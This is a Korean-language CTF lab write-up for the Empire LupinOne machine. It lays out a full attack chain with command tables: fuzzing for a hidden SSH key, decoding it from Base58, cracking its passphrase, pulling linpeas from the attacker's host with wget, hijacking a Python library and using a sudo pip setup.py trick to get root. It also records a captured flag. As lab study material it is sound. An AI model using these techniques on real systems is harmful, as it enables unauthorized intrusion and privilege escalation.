# 5주차 - CTF: Empire LupinOne (숨김키 → SSH → 2단계 권한상승)

> 목표: 숨겨진 SSH 개인키 복원 → icex64 접속 → 라이브러리 하이재킹으로 arsene → pip 트릭으로 root
> 대상: `192.168.56.110` (LupinOne), 공격자 칼리 `192.168.56.71` (host-only)

---

## 1. 명령어 정리

### 네트워크 설정 (nmcli, host-only)

| 명령어 | 기능 |
|---|---|
| `nmcli con mod host-only ipv4.addresses 192.168.56.71/24` | host-only에 수동 IP 지정 |
| `nmcli con up host-only` | 연결 활성화 |
| `ip -br a` | 인터페이스 상태 간략 출력 |

### 정찰 / 퍼징

| 명령어 | 기능 |
|---|---|
| `sudo nmap -sn 192.168.56.0/24` | 호스트 발견(스윕) |
| `sudo nmap -A -p- 192.168.56.110` | 전체 포트 + 서비스/OS 상세 |
| `sudo dirb http://192.168.56.110` | 디렉터리 탐색 |
| `sudo gobuster dir -u http://192.168.56.110 -w .../directory-list-2.3-medium.txt -x php,php.bak,bak,html,zip` | 확장자 지정 디렉터리 브루트포스 |
| `sudo ffuf -u http://192.168.56.110/~FUZZ -w ... -t 200 -c` | `~사용자` 홈 디렉터리 퍼징 |
| `sudo ffuf -u http://192.168.56.110/~secret/.FUZZ -e .py,.txt,.html,... -w ... -ic -fc 403` | 숨김 파일(.) 퍼징, 403 숨김 |

### SSH 키 복원 · 크랙

| 명령어 | 기능 |
|---|---|
| `chmod 600 victim_id_rsa` | 개인키 권한을 소유자만 읽기로(안 그러면 ssh가 거부) |
| `ssh2john victim_id_rsa > hash_password` | 개인키 passphrase를 john 해시 형태로 변환 |
| `john --wordlist=/usr/share/wordlists/fasttrack.txt hash_password` | 사전으로 passphrase 크랙 |
| `ssh -i victim_id_rsa icex64@192.168.56.110` | 복원한 키로 접속 |

### 권한 상승

| 명령어 | 기능 |
|---|---|
| `sudo -l` | 내가 sudo로 돌릴 수 있는 명령 확인 |
| `cat /home/arsene/heist.py` | 돌릴 수 있는 스크립트 내용 분석 |
| `ls -al /usr/lib/python3.9/webbrowser.py` | import 대상 모듈의 권한 확인(쓰기 가능?) |
| `sudo -u arsene /usr/bin/python3.9 /home/arsene/heist.py` | arsene 권한으로 실행 |
| `TF=$(mktemp -d)` | 임시 디렉터리 생성 |
| `sudo /usr/bin/pip install $TF` | 로컬 패키지 설치 트릭으로 root |

### 도구 전달 (공격자 칼리 쪽)

| 명령어 | 기능 |
|---|---|
| `wget .../PEASS-ng/releases/latest/download/linpeas.sh` | linpeas 최신판 다운로드 |
| `sudo python3 -m http.server` | 현재 폴더를 8000 포트로 서빙(피해자에게 전달) |
| `wget http://192.168.56.71:8000/linpeas.sh` | 피해자 서버에서 linpeas 당겨오기 |

---

## 2. 어려운 부분

### (1) 숨김 파일을 ffuf로 퍼징 - `.FUZZ`
- **왜 막혔나**: `~secret/` 안내문에 "개인키를 여기 어딘가 **숨겨뒀다**"고만 적혀 있고, 일반 디렉터리 스캔으로는 `.`으로 시작하는 숨김 파일이 안 잡혔다.
- **어떻게 풀었나**: `ffuf`의 `FUZZ` 위치를 `~secret/.FUZZ` 로 잡아 **점(.)으로 시작하는 파일**을 퍼징. `-e`로 확장자 후보를, `-fc 403`으로 403 응답을, `-ic`로 불필요 결과를 걸러 `.mysecret...` 를 찾아냈다.
- **원리**: `ffuf`는 URL에서 `FUZZ`라고 쓴 자리에 단어를 끼워넣어 위치를 자유롭게 지정할 수 있다. gobuster보다 "어디를 퍼징할지"가 유연해, 숨김 파일 탐색에 맞았다.

### (2) 키가 그냥 안 나옴 - Base58 인코딩 식별·디코드
- **왜 막혔나**: `.mysecret...` 를 열었더니 개인키가 아니라 **의미 없는 긴 문자열**이 나왔다.
- **어떻게 풀었나**: dcode.fr의 **Cipher Identifier**에 넣어 인코딩 종류를 식별 → **Base58**로 판명 → Base58 디코드하니 `-----BEGIN OPENSSH PRIVATE KEY-----` 가 나와 진짜 키를 복원했다.
- **원리**: Base58은 Base64에서 **헷갈리는 문자(0, O, I, l)와 기호(+, /)를 뺀** 58글자 인코딩(비트코인 주소에 쓰임). Identifier가 Base58/62/64를 후보로 여럿 주기 때문에, **식별 → 디코드 시도 → 결과가 말이 되는지 확인**이 한 세트다. 인코딩은 암호화가 아니라, 종류만 알면 그대로 복원된다.

### (3) 파이썬 라이브러리 하이재킹 (icex64 → arsene)
- **왜 막혔나**: `sudo -l` 결과 icex64는 `(arsene) NOPASSWD: python3.9 heist.py` 만 가능했다. `heist.py`는 `import webbrowser` 후 메시지만 출력하는, 건드릴 데가 없어 보이는 코드였다.
- **어떻게 풀었나**: `webbrowser.py`(heist.py가 import하는 표준 모듈)가 **모두 쓰기 가능**(`-rwxrwxrwx`)인 걸 발견 → 거기에 **셸을 띄우는 코드**를 심음 → `sudo -u arsene python3.9 heist.py` 실행 시 `import webbrowser`가 **심은 코드를 arsene 권한으로 실행** → arsene 셸 획득.
- **원리**: 파이썬은 `import` 시 해당 모듈 파일을 **그대로 실행**한다. 권한 있는 프로세스가 import하는 모듈을 내가 수정할 수 있으면, 그 권한으로 내 코드가 돈다.
- > 심은 코드의 정확한 내용은 캡처에 안 보여 단정하지 않음. 결과(arsene 셸 획득)로 보아 셸을 띄우는 한 줄로 추정.

### (4) pip install 로컬 패키지 트릭 (arsene → root)
- **왜 막혔나**: arsene의 `sudo -l`은 `(root) NOPASSWD: /usr/bin/pip`. pip로 어떻게 셸을 따는지가 바로 안 보였다.
- **어떻게 풀었나**: `mktemp -d`로 임시 폴더를 만들고, 그 안 `setup.py`에 셸 실행 코드(`os.execl('/bin/sh', ...)`)를 넣은 뒤 `sudo pip install $TF` 로 **로컬 폴더를 패키지로 설치** → 설치 과정에서 `setup.py`가 root로 실행 → root 셸.
- **원리**: pip는 설치할 때 패키지의 `setup.py`를 실행한다. `sudo pip`가 되면 그 `setup.py`가 root로 돈다(GTFOBins의 pip 기법).
- **곁가지(헷갈림 포인트)**: 처음에 `sudo pip install TF`(변수 아닌 글자 그대로)로 치니, pip가 **인터넷에서 TF라는 패키지를 찾으려다** name resolution 에러로 재시도했다. `$TF`(임시 폴더 경로)로 고쳐야 로컬 설치가 된다. 변수와 문자열의 차이를 짚는 지점.

---

## 3. 내용 정리

### 전체 공격 흐름

1. **정찰**: `nmap -sn`으로 `192.168.56.110` 발견 → `nmap -A -p-`로 웹 서비스 확인.
2. **디렉터리/사용자 탐색**: `dirb`/`gobuster`로 기본 스캔 후, `ffuf`의 `~FUZZ`로 사용자 홈을 퍼징 → `~secret/` 발견.
3. **안내문 → 숨김 파일**: `~secret/` 페이지에 "개인키를 숨겨뒀다"는 icex64의 메시지 → `~secret/.FUZZ`로 숨김 파일 퍼징 → `.mysecret...` 발견.
4. **키 복원**: `.mysecret` 내용이 인코딩됨 → Cipher Identifier로 **Base58** 식별 → 디코드 → OPENSSH 개인키 복원.
5. **passphrase 크랙**: `chmod 600` → `ssh2john`으로 해시 추출 → `john`(fasttrack 사전)으로 passphrase 크랙.
6. **1차 접속**: `ssh -i victim_id_rsa icex64@...` → icex64 셸 + user FLAG(`3mp!r3{I_See_That_You_Manage_To_Get_My_Bunny}`).
7. **점검(linpeas)**: 공격자 칼리에서 `python3 -m http.server`로 linpeas를 서빙하고, 피해자에서 `wget http://192.168.56.71:8000/linpeas.sh` 로 받아 실행 → 권한상승 후보 확인(쓰기 가능한 `webbrowser.py`, `sudo pip` 등).
8. **1차 권한상승 (icex64 → arsene)**: `sudo -l` → `heist.py` 분석 → 쓰기 가능한 `webbrowser.py`에 셸 코드 심기(라이브러리 하이재킹) → `sudo -u arsene python3.9 heist.py` → arsene.
9. **2차 권한상승 (arsene → root)**: `sudo -l` → `(root) NOPASSWD: pip` → `mktemp -d` + `setup.py` 셸 코드 → `sudo pip install $TF` → root → `/root/root.txt`.

### 핵심 개념

**ffuf와 FUZZ 위치 지정**
- URL에 `FUZZ`라고 쓴 자리에 워드리스트 단어를 하나씩 대입. `~FUZZ`(사용자 홈), `~secret/.FUZZ`(숨김 파일)처럼 위치를 자유롭게 잡는다.
- `-e` 확장자 후보, `-fc 403` 특정 상태코드 숨김, `-ic` 불필요 결과 무시, `-t` 스레드 수.

**인코딩 식별과 Base58**
- Base58 = Base64에서 혼동 문자·기호를 뺀 58글자. 비트코인 주소에 쓰임.
- 인코딩은 암호화가 아니다. 종류만 식별하면 디코드로 원문이 그대로 나온다. 개인키를 "인코딩만 해서" 웹에 두는 건 보호가 아니다.

**SSH 개인키와 passphrase**
- 개인키는 `chmod 600`이어야 ssh가 쓴다(너무 열려 있으면 거부).
- 키에 passphrase가 걸려 있어도, `ssh2john` + `john`으로 **약한 passphrase는 사전 공격**으로 깨진다. fasttrack은 작은 기본 사전.

**파이썬 라이브러리 하이재킹**
- `import 모듈` 시 그 모듈 파일이 실행된다. 권한 있는 프로세스가 import하는 모듈을 수정할 수 있으면(여기선 777 `webbrowser.py`), 그 권한으로 내 코드가 실행된다.

**pip 권한상승**
- `sudo pip install <로컬폴더>` 는 폴더의 `setup.py`를 설치 중 실행한다. root로 pip가 돌면 `setup.py`도 root. 로컬 경로(`$TF`)를 넘겨야 하며, 이름만 주면 인터넷 패키지로 찾으려다 실패한다.

**도구 전달: `python -m http.server`**
- 파이썬 내장 간이 웹서버. 현재 폴더를 포트(기본 8000)로 뿌린다. 공격자가 피해자에게 linpeas 등 도구를 넘길 때 단골. 피해자는 `wget`/`curl`로 당겨온다.
- 받을 IP를 찾는 과정: `.101`(No route to host), `.110`(Connection refused, 서버 없음)을 거쳐 `.71`(공격자 칼리, 성공). 어느 IP가 파일을 서빙하는지 맞춰야 한다.

**linpeas**
- `find -perm -4000`, `sudo -l`, 크론, 쓰기 가능 파일 등 권한상승 단서를 한 번에 색으로 표시하는 스크립트. 단, **후보를 짚어줄 뿐** 실제 익스플로잇(라이브러리 하이재킹, pip 트릭)은 직접 구성해야 한다. "도구로 찾고 → 손으로 뚫고"가 한 세트.
